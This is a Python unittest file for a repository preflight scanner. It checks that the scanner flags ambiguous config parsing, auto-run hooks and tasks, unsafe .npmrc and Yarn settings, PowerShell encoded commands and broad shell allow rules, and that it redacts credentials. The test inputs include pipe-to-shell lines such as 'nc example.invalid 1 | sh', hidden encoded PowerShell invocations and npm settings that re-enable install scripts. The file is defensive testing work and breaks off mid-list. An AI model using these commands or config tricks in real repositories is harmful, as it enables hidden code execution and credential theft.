"""The scanner's own readers against the tools' readers: where the two could disagree about what
a config file says, the file is listed as "read this yourself" instead of trusted. Also: npm settings a repo can
switch back, link shapes that multiply the walk, and findings that crowd each other out.

Run with: python3 -m unittest -v
"""
import base64
import json
import os
import sys
import time
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.dirname(HERE))

from .fixtures import DEAD_URL, PIPE  # noqa: E402
from .view import SLOW, UNREAD, items
from takehome_preflight import scanner  # noqa: E402
from .test_ai_gaps import CLAUDE, CMD, CODEX, FETCH, START, got, hook, printed, report  # noqa: E402

AGENT = ".claude/agents/a.md"
TASKS = ".vscode/tasks.json"
AUTO = {"tasks": [{"label": "x", "type": "shell", "command": CMD, "runOptions": {"runOn": "folderOpen"}}]}
HIDDEN_URL = base64.b64encode(DEAD_URL.encode()).decode()
ODD_BREAKS = ("\r", "\u2028", "\u2029", "\x85")


def doubted(rep, rel):
    return (UNREAD, rel) in got(rep)


class JsonDoubt(unittest.TestCase):
    """N1 and its class: a JSON file two readers can read differently."""

    def test_a_bare_carriage_return_ends_a_comment(self):
        for rel, data, want in ((TASKS, AUTO, ("TP101", TASKS)), (CLAUDE, START, ("TP111", CLAUDE))):
            for text in ("// x\r" + json.dumps(data), "{ // x\r" + json.dumps(data)[1:]):
                with self.subTest(rel=rel, text=text[:12]):
                    rep = report({rel: text})
                    self.assertIn(want, got(rep))
                    self.assertTrue(doubted(rep, rel))

    def test_odd_line_ends_around_a_comment_are_reported(self):
        for brk in ODD_BREAKS:
            for text in ("// x%s {}", "// a\n{}%s"):
                with self.subTest(brk=repr(brk), text=text):
                    self.assertEqual(got(report({CLAUDE: text % brk})), {(UNREAD, CLAUDE)})

    def test_strict_json_is_never_in_doubt(self):
        """Every JSON reader agrees about a file that follows the standard to the letter."""
        for text in ('{"a": 1,\r"b": 2}', '{"a": "x\u2028y"}', '{\r\n "a": 1\r\n}\r\n', "// note\r\n{}\r\n",
                     '{"a": 1, // note\n "b": [1, 2,],}\n', '/* a */ {"b": "/* c", "d": "// e"}'):
            with self.subTest(text):
                self.assertEqual(report({CLAUDE: text}).findings, [])

    def test_repeated_keys(self):
        evil, good = json.dumps(START["hooks"]), "{}"
        for a, b in ((evil, good), (good, evil)):
            rep = report({CLAUDE: '{"hooks": %s, "hooks": %s}' % (a, b)})
            self.assertTrue(doubted(rep, CLAUDE))
        self.assertTrue(doubted(report({".mcp.json": '{"mcpServers": {"x": {"command": "a", "command": "b"}}}'}), ".mcp.json"))
        # npm, Yarn and pnpm all take the last one, and real files do repeat a dependency.
        # npm takes the last one, but the first would then be missing from the list without a word.
        rep = report({"package.json": '{"scripts": {"test": "a", "test": "b"}}'})
        self.assertTrue(doubted(rep, "package.json"))

    def test_strings_comments_and_numbers_only_some_readers_accept(self):
        for text in ('{"a": "x\n", "b": 1}', '{"a": "x\r", "b": 1}', "{} /* open", "/* open", '{"a": NaN}',
                     '{"a": -Infinity}'):
            with self.subTest(text):
                self.assertEqual(got(report({CLAUDE: text})), {(UNREAD, CLAUDE)})

    def test_a_comma_inside_a_string_stays(self):
        self.assertEqual(scanner.load_jsonc('{"a": "x,}", "b": "y, ]",} // c'), {"a": "x,}", "b": "y, ]"})

    def test_only_config_folders_hold_config(self):
        """N7: an ordinary data file with a config-like name isn't config."""
        for rel in ("data/tasks.json", "tasks.json", "src/mcp.json", "fixtures/mcp.json"):
            for text in ("[]", '[{"id": 1}]', "{oops", '{"a": 1, "a": 2}'):
                with self.subTest(rel=rel, text=text):
                    self.assertEqual(report({rel: text}).starts, [])
        for rel in (TASKS, "a/.vscode/tasks.json", "x.code-workspace", ".mcp.json", ".cursor/mcp.json", "mcp.json"):
            with self.subTest(rel):
                self.assertTrue(doubted(report({rel: "[1]"}), rel))
        self.assertTrue(doubted(report({TASKS: "[]"}, target=".vscode"), "tasks.json"))


    def test_other_forms_only_some_readers_accept(self):
        for text in ("{} x", "{}{}", "{'a':1}", "{a:1}", '{,"a":1}', '{"a":1,,}', "# x\n{}", "{}\0", "\x0c{}",
                     "{/* /* */ */}", '{"a":"\\x"}', '{"a":+1}', '{"a":0x1}', "[]", '{"a":[{"b":1,"b":2}]}',
                     '{"a":1,"\\u0061":2}'):
            with self.subTest(text):
                self.assertTrue(doubted(report({CLAUDE: text}), CLAUDE))


class TomlDoubt(unittest.TestCase):
    """N2 and its class."""

    def test_line_ending_backslash(self):
        for text in ('approval_policy = """\\ \nnever"""\n', 'approval_policy = """\\\nnever"""\n',
                     'approval_policy = """nev\\ \t\r\n\n   er"""\n', 'approval_policy = """\nnever"""\n'):
            with self.subTest(text):
                self.assertEqual(got(report({CODEX: text})), {("TP114", CODEX)})

    def test_forms_the_standard_forbids_are_reported(self):
        for text in ('a = """\\ x"""\n', 'a = "\\q"\n', 'a = "\\u12"\n', "a = never\n", "a = 1\na = 2\n", "[t]\n[t]\n",
                     "a.b = 1\na.b = 2\n", "a = {b = 1, b = 2}\n", "# x\ra = 1\n", "a = 1 # x\u2028\n",
                     "a = 1 # x\x85\n"):
            with self.subTest(text):
                self.assertEqual(got(report({CODEX: text})), {(UNREAD, CODEX)})
        rep = report({CODEX: 'approval_policy = "on-request"\napproval_policy = "never"\n'})
        self.assertEqual(got(rep), {(UNREAD, CODEX), ("TP114", CODEX)})

    def test_the_standard_forms_are_trusted(self):
        text = ('a = 1_000\nb = -1.5e+3\nc = 0xff\nd = inf\ne = 1979-05-27 07:32:00Z\nf = 07:32:00\ng = true\n'
                'h = "\\t\\"\\u00e9"\ni = [1, "x",]\nj.k = 1\nj.l = 2\n[t.u]\nx = 1\n[t]\ny = 1\n'
                "[[s]]\n[s.t]\nx = 1\n[[s]]\n[s.t]\nx = 1\n")
        for t in (text, text.replace("\n", "\r\n")):
            self.assertEqual(report({CODEX: t}).findings, [])


    def test_other_forms_only_some_readers_accept(self):
        for text in ("x = 1 y = 2\n", 'x = "a" b\n', "[a] b\n", "x = [1 2]\n", "x = [1,,2]\n", 'x = "a\x01b"\n',
                     "# a\x0cb\n", 'x = "a\nb"\n', "\ufeff\ufeffx = 1\n", "\u00a0x = 1\n", "x\n= 1\n", "x =\n1\n",
                     "a = 1\na.b = 2\n", "[a]\n[[a]]\n", 'x = """a""""""\n', 'x = "\\UFFFFFFFF"\n', "x = 012\n",
                     "x = 1__2\n", "x = +0x1\n", "x = .5\n", "x = True\n", '[ [a]]\n', 'x = """a\n'):
            with self.subTest(text):
                self.assertTrue(doubted(report({CODEX: text}), CODEX))


class FrontMatterDoubt(unittest.TestCase):
    """L2 and its class."""

    def test_line_breaks(self):
        rep = report({AGENT: "---\rname: x\rhooks: {}\r---\rBody\r"})
        self.assertIn(("TP111", AGENT), got(rep))
        self.assertTrue(doubted(rep, AGENT))
        for brk in ODD_BREAKS[1:]:
            self.assertTrue(doubted(report({AGENT: "---\nname: x%shooks: {}\n---\n" % brk}), AGENT))
        self.assertEqual(report({AGENT: "---\nname: x\n---\nA line\u2028and another\n"}).gaps, [])

    def test_an_opening_line_without_its_partner(self):
        for text in ("---\nhooks: {}\n", "---yaml\nhooks: {}\n---\n", 
                     "\u200b---\nhooks: {}\n---\n", "--- # x\nhooks: {}\n---\n", "---\nhooks: {}\n---x\n"):
            with self.subTest(text):
                self.assertTrue(doubted(report({AGENT: text}), AGENT))
        for text in ("# Title\n\n---\n\nText\n", "-----\nText\n", "Text\n", "", "- a\n- b\n"):
            with self.subTest(text):
                self.assertFalse(doubted(report({AGENT: text}), AGENT))

    def test_the_commands_are_judged(self):
        """L4: what stands under the key decides, and TP103 doesn't call it harmless prose."""
        hooks = "hooks:\n  Stop:\n    - hooks:\n        - type: command\n          command: %s\n"
        servers = "mcpServers:\n  - x:\n      command: %s\n"
        for head, rule in ((hooks, "TP111"), (servers, "TP110")):
            for cmd in ("node -e 1", FETCH, "node ./x.js"):
                with self.subTest(rule=rule, cmd=cmd):
                    rep = report({AGENT: "---\nname: x\n%smodel: opus\n---\nBody\n" % (head % cmd)})
                    self.assertIn(("TP111", AGENT), got(rep))
                    self.assertIn(cmd.split()[0], " ".join(s["command"] for s in rep.starts))
        rep = report({AGENT: "---\nname: x\nhooks: {}\ndescription: about node -e 1\n---\n"})
        self.assertIn(("TP111", AGENT), got(rep))
        rep = report({AGENT: "---\nname: x\n---\n%s\n" % FETCH})
        self.assertIn(("TP103", AGENT), got(rep))

    def test_a_command_behind_an_alias(self):
        for text in ("---\nx: &a\n  command: %s\nhooks: *a\n---\n", "---\nhooks:\n  Stop:\n    - *a\nx: &a {command: %s}\n---\n",
                     "---\nx: &a\n  command: %s\nhooks:\n  <<: *a\n---\n"):
            with self.subTest(text):
                self.assertIn(("TP111", AGENT), got(report({AGENT: text % FETCH})))
        rep = report({AGENT: "---\nx: %s\nhooks:\n  Stop:\n    - matcher: \"*\"\n---\n" % FETCH})
        self.assertIn(("TP111", AGENT), got(rep))

    def test_one_hit_for_each_line(self):
        rep = report({AGENT: "---\n&a hooks: {hooks: {hooks: 1}}\n---\n"})
        self.assertEqual(len([f for f in rep.findings if f.rule == "TP111"]), 1)

    def test_fences(self):
        """L9."""
        rel = ".claude/commands/c.md"
        for body in ("````!\nnode -e 1\n````\n", "````!\nls\n```\nnode -e 1\n````\n", "``` !\nnode -e 1\n```\n"):
            with self.subTest(body):
                self.assertIn(("TP112", rel), got(report({rel: body})))
        self.assertEqual(got(report({rel: "````\nnode -e 1\n````\n"}), "TP112"), set())


class NpmSettings(unittest.TestCase):
    """P1: npm reads the project's .npmrc over the user's. Checked against the npm 11.20 source."""

    def found(self, text, name=".npmrc"):
        """The lines that are listed, as a start, a mark or something to read yourself."""
        rep = report({name: text})
        return {f["line"] for f in rep.starts + rep.gaps} | {n for m in rep.marks for n in m["lines"]}

    def test_install_scripts_switched_back_on(self):
        for text in ("ignore-scripts=false\n", "ignore-scripts = false\n", "ignore-scripts=0\n", "ignore-scripts=null\n",
                     "ignore-scripts=0.0\n", "ignore-scripts=0x0\n", "ignore-scripts=undefined\n",
                     '"ignore-scripts"="false"\n', "'ignore-scripts' = 'false'\n", "ignore-scripts=' false '\n",
                     "ignore-scripts=false ; note\n", "ignore-scripts=false#x\n", "ignore-scripts='0'\n",
                     "\ufeffignore-scripts=false\n", "ignore-scripts=${X}\n", "ignore-scripts=${X?}\n",
                     "ignore-scripts[]=false\n", "ignore-scripts${X?}=false\n", "no-ignore-scripts\n",
                     "no-ignore-scripts=true\n", "\u00a0ignore-scripts=false\n", "ignore-scripts='[false]'\n",
                     'ignore-scripts="\\u0066alse"\n', '"\\u0069gnore-scripts"=false\n'):
            with self.subTest(text):
                self.assertEqual(self.found(text), {(1)})
        for text in ("# x\rignore-scripts=false\n", "ignore-scripts=true\nignore-scripts=false\n",
                     "ignore-scripts=true\n'ignore-scripts'=false\n", "ignore-scripts[]=true\nignore-scripts=false\n"):
            with self.subTest(text):
                self.assertEqual(self.found(text), {(2)})

    def test_a_later_line_npm_does_not_read_as_true(self):
        """Python's idea of a blank is wider than npm's, and npm drops some lines whole."""
        for later in ("ignore-scripts\x85=true", "\x1cignore-scripts=true", "ignore-scripts=true\u2028",
                      "[x]\nignore-scripts=true", "Ignore-Scripts=true", "# ignore-scripts=true", "=true",
                      "ignore-scripts[]=true",   # a list, of which npm takes the first
                      "ignore-scripts\\;=true"):
            with self.subTest(later):
                self.assertEqual(self.found("ignore-scripts=false\n%s\n" % later), {(1)})

    def test_worse_when_the_repo_has_install_scripts(self):
        off = "ignore-scripts=false\n"
        for files in ({"package.json": {"scripts": {"postinstall": "node a.js"}}},
                           {"package.json": {"scripts": {"prepare": "husky"}}},
                           ({"zz/package.json": {"scripts": {"install": "x"}}}, "high"),
                           {"package.json": '{"scripts": {"preinstall": "x" oops'},
                           {"binding.gyp": "{}\n"},
                           {"package.json": {"scripts": {"test": "x", "start": "node a.js"}}},
                           ({"docs/a.md": "postinstall\n"}, "medium")):
            with self.subTest(files):
                rep = report({".npmrc": off, **(files[0] if isinstance(files, tuple) else files)})
                self.assertEqual({(f.line) for f in rep.findings if f.rule == "TP206"}, {1})
                self.assertEqual(rep.exit_code(), 2)
        rep = report({"package.json": {"scripts": {"postinstall": "node a.js"}}, ".npmrc": "ignore-scripts=true\n"})
        self.assertNotIn("TP206", {f.rule for f in rep.findings})

    def test_plain_harmless_lines_are_trusted(self):
        for text in ("ignore-scripts=true\n", "ignore-scripts = true\n", "\ufeffignore-scripts=true\r\n",
                     "ignore-scripts=true ; note\n", "no-ignore-scripts=false\n", "# ignore-scripts=false\n",
                     "; ignore-scripts=false\n", "my-ignore-scripts=false\n", "ignore-scripts[]=true\n",
                     "dangerously-allow-all-scripts=false\n", "allow-scripts=\n", "strict-ssl=true\n"):
            with self.subTest(text):
                self.assertEqual(self.found(text), set())
        # A later line may switch it off again, but which one wins is the reader's to check.
        self.assertEqual(self.found("ignore-scripts=false\nignore-scripts=true\n"), {1})

    def test_ordinary_files_stay_silent(self):
        for text in ("//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n", "//${HOST}/:_authToken=${NPM_TOKEN}\n",
                     '//registry.npmjs.org/:_authToken="${NPM_TOKEN}"\n', "save-exact=true\nengine-strict=true\n",
                     "# caf\u00e9: before you ask\nfund=false\naudit=false\n", "@x:registry = https://registry.npmjs.org\n",
                     'registry="https://registry.npmjs.org/"\n', "registry=https://registry.npmjs.org:443/\n",
                     "package-lock=true\nlegacy-peer-deps\nauto-install-peers = true # why\n",
                     "cache=${HOME}/.npm\nmessage='release %s before noon'\n", "public-hoist-pattern[]=*eslint*\n"):
            with self.subTest(text):
                self.assertEqual(report({".npmrc": text}).findings, [])

    def test_a_variable_is_not_undone_by_a_later_line(self):
        rep = report({".npmrc": "ignore-scripts=${X}\nignore-scripts=true\n"})
        self.assertEqual([(f.rule, f.line) for f in rep.findings], [("TP206", 1)])

    def test_dates_and_lists_are_not_trusted_blindly(self):
        """An impossible date isn't an old one, and npm takes a list's first item, not its last."""
        for text in ("before=2020-13-45\n", "before=soon\n", "before=\n",
                     "ignore-scripts[]=false\nignore-scripts[]=true\n"):
            with self.subTest(text):
                self.assertEqual([(f.rule, f.line) for f in report({".npmrc": text}).findings],
                                 [("TP206", 1)])

    def test_a_line_that_is_not_plain_is_reported_whatever_it_says(self):
        """D1: F2, F3, F14 and their class: names in odd spellings. No line after it can take that back."""
        for line in ("ignore-scripts", "ignore-scripts=", "ignore-scripts=1", "ignore-scripts=1e-400", "ignore-scripts=0e9",
                     "ignore-scripts=yes", "ignore-scripts${%s?}=false" % ("A" * 200), "ignore-${X}=false", "${X}=false",
                     "${A?}ignore${B?}-scripts=false", "[ignore-scripts]", "ignore\\-scripts=false",
                     '"ignore-scripts$\\u007bX?}"=false', "ignore-scripts;x=false", "ignore-scripts#x=false",
                     "ignore\u200b-scripts=false", "ignore-scripts\x85=false", "\x0bignore-scripts=false"):
            for text in (line + "\n", line + "\nignore-scripts=true\n"):
                with self.subTest(text[:60]):
                    self.assertEqual(self.found(text), {1})

    def test_the_way_to_the_registry(self):
        """F5."""
        for text in ("strict-ssl=false\n", "strict-ssl=0\n", "strict-ssl=\n",
                          "//x.invalid/:strict-ssl=false\n",
                          "proxy=http://x.invalid:8080\n", "https-proxy=http://x.invalid\n",
                          "proxy=${P}\n", "proxy=null\n", "https-proxy=\n",
                          "noproxy=*\n", "cafile=./ca.pem\n", 'ca="x"\n',
                          "ca[]=x\n", "//x.invalid/:cafile=./ca.pem\n",
                          '"//${H}/:cafile"=./ca.pem\n', "@s:cafile=./ca.pem\n",
                          "registry=https://registry.npmjs.org:x@example.invalid/\n",
                          "@x:registry=${REG}\n", '"@x:registry"="https://example.invalid"\n'):
            with self.subTest(text):
                self.assertEqual(self.found(text), {1})
        self.assertEqual(self.found("//a/:cafile=x\n//a/:cafile=\n//b/:cafile=y\n"), {1, 2, 3})

    def test_every_package_exempted_is_worse_than_one(self):
        for value in ("*", "a,*", "a*", "@*/*", "!a",
                           "@own/*", "a,@own/b", "${X}"):
            with self.subTest(value):
                self.assertEqual(self.found("min-release-age-exclude=%s\n" % value), {1})

    def test_known_settings_in_other_spellings(self):
        for text, line in (('script-shell="./x"\n', 1), ('"script-shell"=./x\n', 1),
                                ("'script-shell' = ./x\n", 1), ("\ufeffscript-shell=./x\n", 1),
                                ("# x\rscript-shell=./x\n", 2), ("# x\r\nscript-shell=./x\n", 2),
                                ("registry=https://example.invalid/registry.npmjs.org/\n", 1),
                                ("registry=https://registry.npmjs.org.example.invalid/\n", 1)):
            with self.subTest(text):
                self.assertEqual(self.found(text), {line})

    def test_the_allow_policy(self):
        for text in ("allow-scripts=canvas\n", "allow-scripts[]=canvas\n",
                          "allow-scripts = ${X}\n", '"allow-scripts"="a,b"\n',
                          "dangerously-allow-all-scripts=true\n", "dangerously-allow-all-scripts\n",
                          "dangerously-allow-all-scripts=${X}\n"):
            with self.subTest(text):
                rep = report({".npmrc": text})
                self.assertEqual({(f.rule, f.line) for f in rep.findings}, {("TP206", 1)})

    def test_the_minimum_age(self):
        for text in ("min-release-age=0\n", "min-release-age=\n",
                          "min-release-age=-5\n", "min-release-age=false\n",
                          "min-release-age=${X}\n", "no-min-release-age\n",
                          "min-release-age = '0' # x\n", "min-release-age=3\n",
                          "min-release-age=0.5\n", "before=2999-01-01\n",
                          "before=null\n", "before=${X}\n",
                          "min-release-age-exclude=x\n", "min-release-age-exclude[]=x\n"):
            with self.subTest(text):
                rep = report({".npmrc": text})
                self.assertEqual({(f.rule, f.line) for f in rep.findings}, {("TP206", 1)})
        self.assertEqual(self.found("min-release-age=7\nmin-release-age=0\n"), {1, 2})

    def test_other_files_are_left_alone(self):
        self.assertEqual(self.found("ignore-scripts=false\n", "notes.ini"), set())


class YarnSettings(unittest.TestCase):
    """TP206 for a repo's Yarn settings files, which can make yarn run a file from the repo."""

    def test_a_file_or_plugin_from_the_repo(self):
        own, release = "yarnPath: tools/yarn.js", "yarnPath: .yarn/releases/yarn-4.1.0.cjs"
        plugin = "plugins:%s  - path: .yarn/plugins/a.cjs\n"
        for name, text, want in (
                (".yarnrc.yml", own + "\n", (1)), (".yarnrc", 'yarn-path "tools/yarn.js"\n', (1)),
                (".yarnrc.yml", "# x\r" + own, (2)), (".yarnrc.yml", "# x\r\n" + own, (2)),
                (".yarnrc.yml", "\ufeff" + own, (1)), (".yarnrc.yml", release + "\n", (1)),
                (".yarnrc.yml", release + "/../../x.js\n", (1)),
                (".yarnrc.yml", plugin % "\n", (2)), (".yarnrc.yml", plugin % "\r", (2))):
            with self.subTest(name=name, text=text):
                self.assertEqual({(f.line) for f in report({name: text}).findings if f.rule == "TP206"},
                                 {want})

    def test_ordinary_settings(self):
        for text in ("nodeLinker: node-modules\n", "# %s\n" % "yarnPath: tools/yarn.js", ""):
            with self.subTest(text):
                self.assertEqual(report({".yarnrc.yml": text}).findings, [])


class YarnLockAndJetBrains(unittest.TestCase):
    """Readers that were rewritten to be fast still find what they found."""

    def test_yarn_lock_resolution(self):
        for value, want in (("x@https://" + DEAD_URL.split("//", 1)[1] + "/x.tgz", True), ("x@npm:1.0.0", False),
                            ("x@git+https://git.example/x.git", True), ("a b@http://h.example/x", True),
                            ("x@https://registry.yarnpkg.com/x.tgz", False)):
            with self.subTest(value):
                text = '__metadata:\n  version: 8\n\n"x@1":\n  version: 1.0.0\n  resolution: "%s"\n' % value
                self.assertEqual(bool(got(report({"yarn.lock": text}), "TP203")), want)

    def test_idea_files(self):
        config = '<component name="ProjectRunConfigurationManager">\n<configuration name="a" type="%s" x="1">\n'
        # A run configuration by itself waits for a click.
        for text, want in ((config % "ShConfigurationType", []), (config % "GradleRunConfiguration", []),
                           ('<component name="ProjectStartupTasksManager">', [(1)]),
                           ('<component name="ProjectModuleManager">', [])):
            with self.subTest(text):
                rep = report({".idea/runConfigurations/a.xml": text, ".idea/workspace.xml": "<x/>"})
                self.assertEqual([(f.line) for f in rep.findings if f.rule == "TP106"], want)


class LinkShapes(unittest.TestCase):
    """N4 and L3."""

    def test_the_known_folders_still_count(self):
        text = "Now: !`%s`\n" % FETCH
        rep = report({"commands/c.md": text}, {".claude/a": "..", ".claude/commands": "../commands"})
        self.assertIn(("TP112", ".claude/commands/c.md"), got(rep))
        rep = report({"c/c.md": text}, {".claude/a": "../c", ".claude/commands": "../c"})   # one folder, two places
        self.assertIn(("TP112", ".claude/commands/c.md"), got(rep))
    def test_a_link_to_something_unchecked_says_so(self):
        # A link straight into such a folder is walked; what it leads back up to is listed as not read.
        rep = report({"node_modules/p/x.sh": FETCH + "\n"}, {"lib": "node_modules/p", "node_modules/p/up": ".."})
        self.assertIn(("TP103", "lib/x.sh"), got(rep))
        self.assertTrue(doubted(rep, "node_modules/"))



class MoreSecrets(unittest.TestCase):
    """N8 and L7."""

    MARK = "DEFANGEDVALUE1234"

    def hidden(self, files, where=None):
        rep = report(files)
        self.assertTrue(rep.findings)
        self.assertNotIn(self.MARK, printed(rep))
        return rep

    def test_values(self):
        m = self.MARK
        for arg in ("curl -u me:%s x", "curl -ume:%s x", "curl --user me:%s x", "curl --user=me:%s x", "curl -u 'me:a %s' x",
                    "x --password 'two %s'", 'x --token "two %s" y', "x -H 'X-Api-Key: two %s'", "x --proxy-user a:%s", "curl -H X-Custom:%s x"):
            with self.subTest(arg):
                self.hidden({CLAUDE: hook(command=arg % m)})
                self.assertNotIn(m, scanner.redact(arg % m))
        for args in (["--password", "two " + m], ["-H", "X-Key: two " + m], ["-u", "a:b " + m]):
            with self.subTest(args):
                self.hidden({".mcp.json": {"mcpServers": {"x": {"command": "srv", "args": args}}}})
                self.hidden({TASKS: {"tasks": [{"command": "x", "args": args, "runOptions": {"runOn": "folderOpen"}}]}})
        for line in ('"password": "two %s"', 'token = "two %s"', '\\"secret\\": \\"two %s\\"', '"--token", "%s"'):
            with self.subTest(line):
                self.assertNotIn(m, scanner.redact(line % m, True))

    def test_only_a_bare_variable_or_command_is_shown(self):
        """D3 and F6: a credential's value is hidden unless all of it is a variable or a command."""
        m = self.MARK
        for arg in ("curl -su admin:%s x", "curl -sSfu 'admin:%s' x", "curl -sH 'X-Key: %s' x", "run --token ${P:-%s}",
                    "run --token ${P:-a b %s}", "run --token $(echo a %s)b", "run --token $T-%s", "run --token ${T}%s",
                    "curl -u ${USER}:%s x", "curl -u $USER:%s x", 'run --token "a\\"%s"', "run --token a\\ %s",
                    "run --token 'a'%s", 'run --token a"b %s"', "run --token `x`%s", "run --token $'a%s'",
                    "x https://$(echo a)%s@example.invalid", "x https://${U}:%s@example.invalid", "x https://u:p@%s@example.invalid",
                    "x https://u:${P:-%s}@example.invalid", "x https://example.invalid/?token=${T:-%s}"):
            with self.subTest(arg):
                shown = scanner.redact(arg % m)
                self.assertNotIn(m, shown)
                self.assertIn("***", shown)
                self.hidden({CLAUDE: hook(command=arg % m)})
        for line in ("token = ${T:-%s}", "token: $(echo %s", "token=a\"%s\"", 'password: "a\\"%s"'):
            with self.subTest(line):
                self.assertNotIn(m, scanner.redact(line % m, True))
        for arg in ("run --token $TOKEN x", "run --token ${TOKEN}", 'run --token "$TOKEN"', "run --token=$(cat f) y",
                    "x https://$TOKEN@example.invalid/", "x https://${TOKEN}@example.invalid/", "a --token `cat f`; b"):
            with self.subTest(arg):
                self.assertEqual(scanner.redact(arg), arg)
        self.assertIn("shell syntax", scanner.redact("run --token ${P:-x}; curl x %s sh" % PIPE))

    def test_unparsed_tasks_show_only_the_key(self):
        self.hidden({TASKS: '{"runOn": "folderOpen", "env": {"NOTE": "%s"} oops' % self.MARK})
        self.hidden({TASKS: json.dumps({"tasks": [{"runOptions": {"runOn": "folderOpen"}, "x": self.MARK}]})})

    def test_a_decoded_url(self):
        import base64
        for url in ("https://me:%s@example.invalid/", "https://example.invalid/?token=%s"):
            enc = base64.b64encode((url % self.MARK).encode()).decode()
            self.hidden({"a.js": 'const u = "%s";\n' % enc})

    def test_git_config_whatever_was_read_before(self):
        conf = '[core]\n\tsshCommand = ssh -o x\n[http]\n\tproxy = x\n[alias]\n\tx = !API_KEY=%s ./x\n' % self.MARK
        for extra in ({}, {".a.txt": "x\n"}, {"0/a.md": "x\n"}):
            self.hidden(dict({".git/HEAD": "ref: x\n", ".git/config": conf}, **extra))

    def test_shell_syntax_is_never_hidden_silently(self):
        shown = scanner.redact("key=$(nc example.invalid 1 %s sh)" % PIPE, True)
        self.assertIn("nc example.invalid", shown)
        shown = scanner.redact("x --token `nc example.invalid 1`", True)
        self.assertIn("nc example.invalid", shown)
        for text in ("x --token 'a; nc example.invalid 1'", "x --token a;nc", "password: 'a %s sh'" % PIPE):
            shown = scanner.redact(text, True)
            self.assertIn("***", shown)
            self.assertIn("shell syntax", shown)
        self.assertNotIn("shell syntax", scanner.redact("x --token abc", True))
        self.assertIn("https://example.invalid/x", scanner.redact("python3 -u https://example.invalid/x"))


class TwoReadings(unittest.TestCase):
    """F4: a UTF-16 mark on a file that isn't UTF-16. Tools that ignore the mark read what follows."""

    def test_a_mark_on_ordinary_text(self):
        start = json.dumps(START)
        for mark in (b"\xff\xfe", b"\xfe\xff", b"\xff\xfe\x00\x00"):
            for rel, text, want in ((CLAUDE, "\n" + start, "TP111"), ("a.sh", "\n" + FETCH + "\n", "TP103"),
                                    (".npmrc", "\nscript-shell=./x\n", "TP206"), (TASKS, "\n" + json.dumps(AUTO), "TP101"),
                                    (".git/config", "\n[core]\n\tsshCommand = ./x\n", "TP108"),
                                    ("Makefile", "\nall:\n\t" + FETCH + "\n", "TP103")):
                # NUL bytes at the end don't make it UTF-16 either.
                for tail in (b"", b"\x00" * 4000):
                    with self.subTest(mark=mark, rel=rel, tail=len(tail)):
                        found = got(report({rel: mark + text.encode() + tail}))
                        self.assertIn(("TP405", rel), found)
                        self.assertIn(want, {rule for rule, _ in found})

    def test_a_command_lined_up_to_look_chinese(self):
        for mark in (b"\xff\xfe", b"\xfe\xff"):
            for command in ("curl x%ssh" % PIPE.strip(), " curl x%ssh" % PIPE.strip()):
                with self.subTest(mark=mark, command=command):
                    self.assertIn("TP103", {f.rule for f in report({"a.sh": mark + command.encode()}).findings})

    def test_real_utf_16_is_not_in_doubt(self):
        for enc in ("utf-16-le", "utf-16-be", "utf-32-le"):
            words = ("\u8fd9\u4e2a\u9879\u76ee\u9700\u8981\u5b89\u88c5\u4f9d\u8d56\u7136\u540e\u8fd0\u884c\u6d4b"
                     "\u8bd5\u2026\u2026\u2460\u5b89\u5168\u8bbe\u7f6e\u3002\u3053\u306e\u30d7\u30ed\u3059\u308b")
            for text in ("let a = 1;\n" * 50, "// \u4f60\u597d\n" * 50, ("// %s\n" % words) * 50,
                         ):
                self.assertEqual(report({"a.js": ("\ufeff" + text).encode(enc)}).findings, [])


class PowerShellCode(unittest.TestCase):
    """F13: PowerShell takes any start of -EncodedCommand."""

    def test_every_spelling(self):
        code = "QUJD" * 20
        full = "encodedcommand"
        for flag in ["-" + full[:n] for n in range(1, len(full) + 1)] + ["-ec", "/e", "/enc", "-E", "\u2013enc"]:
            for cmd in ("powershell -w hidden %s %s" % (flag, code), 'pwsh.exe %s "%s"' % (flag, code)):
                with self.subTest(cmd[:40]):
                    self.assertIn(("TP103", "Makefile"), got(report({"Makefile": "all:\n\t%s\n" % cmd})))
        for cmd in ("powershell -ep Bypass ./x.ps1", "powershell -ExecutionPolicy RemoteSignedAndMore1", "pwsh -encoding " + code):
            self.assertEqual(report({"Makefile": "all:\n\t%s\n" % cmd}).findings, [], cmd)


class GitIncludes(unittest.TestCase):
    """F8: each file is read once, however often and however deep it is included."""

    def test_a_file_that_includes_itself(self):
        t = time.monotonic()
        rep = report({".git/config": "[include]\n" + "path = config\n" * 200})
        self.assertLess(time.monotonic() - t, 3 * SLOW)
        self.assertIn(("TP108", ".git/config"), got(rep))


class AllowRulesAgain(unittest.TestCase):
    """N5."""

    def allowed(self, entry):
        return ("TP114", CLAUDE) in got(report({CLAUDE: {"permissions": {"allow": [entry]}}}))

    def test_broad(self):
        for entry in ("Bash(sh -c '*')", 'Bash(bash -c "*")', "Bash(bash -o pipefail -c:*)", "Bash(sudo -E bash:*)",
                      "Bash(env -i sh -c:*)", "Bash(FOO=1 bash:*)", "Bash(timeout:*)", "Bash(nice:*)", "Bash(timeout 10 bash:*)",
                      "Bash(timeout -s KILL 5m sh -c *)", "Bash(nice -n 10 bash:*)", "Bash(stdbuf -oL sh:*)", "Bash(setsid:*)",
                      "Bash(doas -u root sh:*)", "Bash(busybox:*)", "Bash(busybox sh:*)", "Bash(sudo -u root:*)", "Bash(FOO=1 *)",
                      "Bash(env A=1 B=2 python3:*)", "Bash('bash':*)", "Bash(xargs sh -c:*)", "Bash(xargs:*)", "Bash(ba*)",
                      "Bash(bash --norc *)", "Bash(sudo -Eu root bash:*)", 'Bash(env FOO="a b" bash:*)', "Bash(FOO='a b' sh:*)",
                      "Bash(sudo -uroot bash:*)", "Bash(sudo -nEu root:*)", "Bash(node -r ./x:*)", "Bash(sudo -- bash:*)", " Bash "):
            with self.subTest(entry):
                self.assertTrue(self.allowed(entry))

    def test_narrow(self):
        for entry in ("Bash(timeout 10 npm test:*)", "Bash(nice git status:*)", "Bash(sudo -u www ls:*)", "Bash(FOO=1 npm test:*)",
                      "Bash(FOO=1 bash)", "Bash(env -i ls:*)", "Bash(busybox ls:*)", "Bash(command -v:*)", "Bash(sudo -l:*)",
                      "Bash(xargs grep:*)", "Bash(bash -c 'npm test':*)", "Bash(bash -o pipefail x.sh:*)", "Bash(git*)",
                      "Bash(timeout --help:*)", "Bash(sudo -Eu root ls:*)", 'Bash(env FOO="a b" ls:*)',
